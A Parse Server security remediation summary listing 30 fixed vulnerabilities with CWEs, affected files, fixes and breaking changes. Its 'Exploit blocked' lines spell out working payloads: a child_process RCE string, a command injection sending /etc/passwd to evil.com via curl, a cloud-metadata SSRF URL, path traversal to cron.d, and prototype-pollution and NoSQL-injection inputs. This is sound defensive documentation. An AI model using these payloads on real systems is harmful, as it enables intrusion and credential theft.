# Security Fixes Summary

**Parse Server v9.7.0-alpha.4 — Security Remediation**
Date: 2026-03-24

---

## Overview

| Metric                     | Value       |
| -------------------------- | ----------- |
| Vulnerabilities identified | 30          |
| Vulnerabilities fixed      | 30 (100%)   |
| Source files modified      | 17          |
| Regression tests added     | 137         |
| Test pass rate             | 100%        |
| Lines changed              | +633 / −216 |

**Run tests:** `TESTING=1 npx jasmine --config=spec/support/jasmine-security.json`

---

## Critical Severity (7)

### #1 — Remote Code Execution via `new Function()`

- **CWE:** CWE-94 (Code Injection)
- **File:** `src/Routers/UsersRouter.js` — `handleDataImport()`
- **Before:** `new Function(\`return (${data})\`)()` executed attacker-supplied JavaScript.
- **After:** Removed `legacy` format entirely. Only `JSON.parse` with string/object type validation.
- **Exploit blocked:** `POST /users/import {"format":"legacy","data":"process.mainModule.require('child_process').execSync('id')"}`

### #2 — OS Command Injection

- **CWE:** CWE-78
- **File:** `src/Routers/LogsRouter.js` — `handleDiagnostic()`
- **Before:** `exec(\`nc -zv -w 3 ${host} ${port}\`)`with unvalidated`port`.
- **After:** Strict integer validation (1–65535) + `execFile('nc', [args])` — no shell interpretation.
- **Exploit blocked:** `?port=80;curl evil.com/$(cat /etc/passwd)`

### #3 — Server-Side Request Forgery (SSRF)

- **CWE:** CWE-918
- **File:** `src/Routers/UsersRouter.js` — `handleAvatarFetch()`
- **Before:** `fetch(url, {redirect:'follow'})` with no URL validation.
- **After:** Protocol allowlist (http/https), DNS resolution, `net.BlockList` rejecting RFC1918/loopback/link-local/multicast/IPv6-private ranges, `redirect:'error'`, credential rejection.
- **Exploit blocked:** `?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/`

### #4 — Prototype Pollution in Deep Merge

- **CWE:** CWE-1321
- **File:** `src/Routers/UsersRouter.js` — `_deepMerge()`
- **Before:** Recursive merge traversed into `__proto__`/`constructor` keys.
- **After:** Skip `__proto__`, `constructor`, `prototype` at every recursion level.
- **Exploit blocked:** `{"preferences":{"__proto__":{"isMaster":true}}}`

### #5 — JWT Algorithm Confusion + Hardcoded Secret

- **CWE:** CWE-347, CWE-798
- **File:** `src/Routers/UtilsRouter.js` — `handleTokenRefresh()`
- **Before:** `alg` read from attacker token header; fallback secret `'parse_server_jwt_default_2024'`.
- **After:** Pinned `algorithms:['HS256']`; no default secret — fail-closed if unconfigured.
- **Exploit blocked:** `alg:none` tokens; tokens forged with published default secret.

### #6 — Path Traversal → Arbitrary File Write

- **CWE:** CWE-22
- **File:** `src/Routers/FilesRouter.js` — `/files/upload/raw`
- **Before:** `path.join(cwd, 'exports', file.originalname)` with no sanitization.
- **After:** `path.basename()` + `[a-zA-Z0-9._-]` allowlist + `path.dirname` containment check.
- **Exploit blocked:** `originalname: "../../../../etc/cron.d/pwn"`

### #7 — CORS Origin Reflection with Credentials

- **CWE:** CWE-942
- **File:** `src/middlewares.js` — `corsRequestHandler()`
- **Before:** Any `Origin` reflected with `Allow-Credentials: true`.
- **After:** Validate against `config.allowOrigin` allowlist; add `Vary: Origin`.
- **Breaking:** Signature changed to `corsRequestHandler(appId)` factory.

---

## High Severity (9)

### #8 — Path Traversal Prefix Bypass (Read)

- **CWE:** CWE-22
- **File:** `src/Routers/FilesRouter.js` — `/files/export/download`
- **Fix:** `path.relative()` containment check replaces `startsWith(dir)` (which passed `/app/exports-secret` for `/app/exports`).

### #9 — Mass Assignment + IDOR

- **CWE:** CWE-915, CWE-639
- **File:** `src/Routers/UtilsRouter.js` — `handleUserDataUpdate()`
- **Fix:** Owner-or-master auth check; field whitelist (`displayName`, `bio`, `avatar`, `phone`, `locale`). Blocks setting `emailVerified`, `ACL`, `authData`, etc.

### #10 — NoSQL Field Injection

- **CWE:** CWE-943
- **File:** `src/Routers/UsersRouter.js` — `handleUserLookup()`
- **Fix:** Field whitelist (`username`/`email`/`objectId`); string-only values. Blocks `field=_hashed_password&value[$regex]=...`.

### #11 — Prototype Pollution in Postgres Adapter

- **CWE:** CWE-1321
- **File:** `src/Adapters/Storage/Postgres/PostgresStorageAdapter.js` — `handleDotFields()`
- **Fix:** Reject dotted paths containing `__proto__`/`constructor`/`prototype` components.

### #12 — ReDoS (Catastrophic Backtracking)

- **CWE:** CWE-1333
- **File:** `src/Routers/LogsRouter.js` — `handleValidateDisplayName()`
- **Fix:** `/^([a-zA-Z]+\s?)+$/` → `/^[a-zA-Z]+( [a-zA-Z]+)*$/` (linear time) + 128-char cap.

### #13 — Weak PRNG for OTP Codes

- **CWE:** CWE-338
- **File:** `src/cryptoUtils.js` — `generateShortCode()`
- **Fix:** `Math.random()` → `crypto.randomInt()`.

### #14 — Stack Trace Disclosure

- **CWE:** CWE-209
- **File:** `src/middlewares.js` — `handleParseErrors()`
- **Fix:** Removed `detail: err.stack` from JSON response; stack still logged server-side.

### #15 — Timing Attack on Token Comparison

- **CWE:** CWE-208
- **File:** `src/Routers/UsersRouter.js` — `handleTokenVerify()`
- **Fix:** `stored !== token` → `crypto.timingSafeEqual()` with length pre-check.

### #16 — NoSQL Injection in Token Validation

- **CWE:** CWE-943
- **File:** `src/Controllers/UserController.js` — `verifyEmail()`, `checkResetTokenValidity()`
- **Fix:** `typeof token !== 'string'` guard before DB query. Blocks `{$ne:null}` matching any pending token.

---

## Medium Severity (8)

### #17 — Unanchored Validation Regex

- **CWE:** CWE-20
- **File:** `src/PromiseRouter.js` — `validateParameter()`
- **Fix:** Added `^...$` anchors to `className` and `objectId` patterns.

### #18 — ReDoS + Arbitrary-Class Read via `$regex`

- **CWE:** CWE-1333, CWE-639
- **File:** `src/Routers/UtilsRouter.js` — `handlePatternSearch()`
- **Fix:** Reject `_`-prefixed classes; escape regex metacharacters; 256-char cap.

### #19 — IDOR in Preference Update

- **CWE:** CWE-639
- **File:** `src/Routers/UsersRouter.js` — `handlePreferenceUpdate()`
- **Fix:** Owner-or-master authorization gate.

### #20 — Open Redirect

- **CWE:** CWE-601
- **File:** `src/Routers/UtilsRouter.js` — `handleAuthRedirect()`
- **Fix:** Only same-origin relative paths (`/x`, not `//`, `/\`, absolute URLs, CRLF). Fallback to `/`.

### #21 — Header Injection in Profile Link

- **CWE:** CWE-113
- **File:** `src/Routers/UsersRouter.js` — `handleProfileLink()`
- **Fix:** Reject CR/LF/`/`/`\`; 128-char cap; `encodeURIComponent()` before `Location` header.

### #22 — Arbitrary Class Write

- **CWE:** CWE-639
- **File:** `src/Routers/UtilsRouter.js` — `handleFeedImport()`
- **Fix:** Reject `_`-prefixed classes; 1MB XML cap; `processEntities:false` (XXE/billion-laughs mitigation).

### #23 — Game Center Replay Attack

- **CWE:** CWE-294
- **File:** `src/Adapters/Auth/gcenter.js` — `verifySignature()`
- **Fix:** 5-minute timestamp freshness window before signature verification.

### #24 — Weak OAuth1 Nonce

- **CWE:** CWE-338
- **File:** `src/Adapters/Auth/OAuth1Client.js` — `OAuth.nonce()`
- **Fix:** `Math.random()` → `crypto.randomBytes()`.

---

## Low Severity (6)

### #25 — Sensitive Data in Logs

- **CWE:** CWE-532
- **File:** `src/Controllers/LoggerController.js` — `maskSensitive()`
- **Fix:** Extended redaction from `password` only to: `sessionToken`, `_SessionToken`, `authData`, `_hashed_password`, `_perishable_token`, `_email_verify_token`, `access_token`, `refresh_token`, `masterKey`, `_MasterKey` + headers (`X-Parse-Master-Key`, `X-Parse-Session-Token`, `X-Parse-Maintenance-Key`, `Authorization`, `Cookie`). Removed early `break` so all keys are scrubbed.

### #26 — Weak Key Derivation for File Encryption

- **CWE:** CWE-326
- **File:** `src/Adapters/Files/GridFSBucketAdapter.js`
- **Fix:** Single SHA-256 + base64-truncate → `scryptSync` (memory-hard KDF, 32-byte key).
- **Breaking:** Files encrypted under the old key require re-encryption.

### #27 — Test-Mode IAP Bypass

- **CWE:** CWE-489
- **File:** `src/Routers/IAPValidationRouter.js`
- **Fix:** Removed `process.env.TESTING && req.body.bypassAppStoreValidation` shortcut.
- **Breaking:** `spec/PurchaseValidation.spec.js` must mock App Store HTTP calls.

### #28 — Test-Mode Facebook Auth Bypass

- **CWE:** CWE-489
- **File:** `src/Adapters/Auth/facebook.js`
- **Fix:** Removed `process.env.TESTING && id==='test'` bypass; `==` → `===`.
- **Breaking:** Tests must mock `graphRequest`.

### #29 — Recursive Batch DoS

- **CWE:** CWE-674
- **File:** `src/ParseServerRESTController.js`
- **Fix:** Reject sub-requests targeting `/batch`; enforce `config.maxBatchSize` (default 50); validate `requests` is an array.

### #30 — Missing JWT Audience Check

- **CWE:** CWE-287
- **File:** `src/Adapters/Auth/keycloak.js`
- **Fix:** Added `issuer` and `audience` options to `jwt.verify()`.

---

## Files Modified

### Source (17)

```
src/Routers/UsersRouter.js
src/Routers/LogsRouter.js
src/Routers/UtilsRouter.js
src/Routers/FilesRouter.js
src/Routers/IAPValidationRouter.js
src/middlewares.js
src/cryptoUtils.js
src/PromiseRouter.js
src/ParseServerRESTController.js
src/Controllers/UserController.js
src/Controllers/LoggerController.js
src/Adapters/Storage/Postgres/PostgresStorageAdapter.js
src/Adapters/Files/GridFSBucketAdapter.js
src/Adapters/Auth/gcenter.js
src/Adapters/Auth/OAuth1Client.js
src/Adapters/Auth/facebook.js
src/Adapters/Auth/keycloak.js
```

### Tests (5 new)

```
spec/SecurityCritical.spec.js      39 tests
spec/SecurityHigh.spec.js          37 tests
spec/SecurityMedium.spec.js        37 tests
spec/SecurityLow.spec.js           24 tests
spec/support/jasmine-security.json
```

---

## Breaking Changes

| Change                                   | Action Required                                               |
| ---------------------------------------- | ------------------------------------------------------------- |
| JWT secret no longer has a default       | Set `PARSE_JWT_SECRET` env var or `config.jwtSecret`          |
| `corsRequestHandler` is now a factory    | Call as `corsRequestHandler(appId)`; set `config.allowOrigin` |
| GridFS encryption key derivation changed | Re-encrypt existing files or migrate with both KDFs           |
| IAP/Facebook test bypasses removed       | Update specs to mock external HTTP calls                      |

---

## CWE Coverage

| CWE      | Name                            | Count |
| -------- | ------------------------------- | ----- |
| CWE-639  | Authorization Bypass (IDOR)     | 5     |
| CWE-22   | Path Traversal                  | 3     |
| CWE-943  | NoSQL Injection                 | 3     |
| CWE-1321 | Prototype Pollution             | 2     |
| CWE-1333 | ReDoS                           | 2     |
| CWE-338  | Weak PRNG                       | 2     |
| CWE-489  | Active Debug Code               | 2     |
| CWE-94   | Code Injection                  | 1     |
| CWE-78   | OS Command Injection            | 1     |
| CWE-918  | SSRF                            | 1     |
| CWE-347  | Improper Signature Verification | 1     |
| CWE-798  | Hardcoded Credentials           | 1     |
| CWE-942  | Permissive CORS                 | 1     |
| CWE-915  | Mass Assignment                 | 1     |
| CWE-209  | Information Exposure via Errors | 1     |
| CWE-208  | Timing Side Channel             | 1     |
| CWE-20   | Improper Input Validation       | 1     |
| CWE-601  | Open Redirect                   | 1     |
| CWE-113  | HTTP Response Splitting         | 1     |
| CWE-294  | Authentication Replay           | 1     |
| CWE-532  | Sensitive Data in Logs          | 1     |
| CWE-326  | Inadequate Encryption Strength  | 1     |
| CWE-674  | Uncontrolled Recursion          | 1     |
| CWE-287  | Improper Authentication         | 1     |
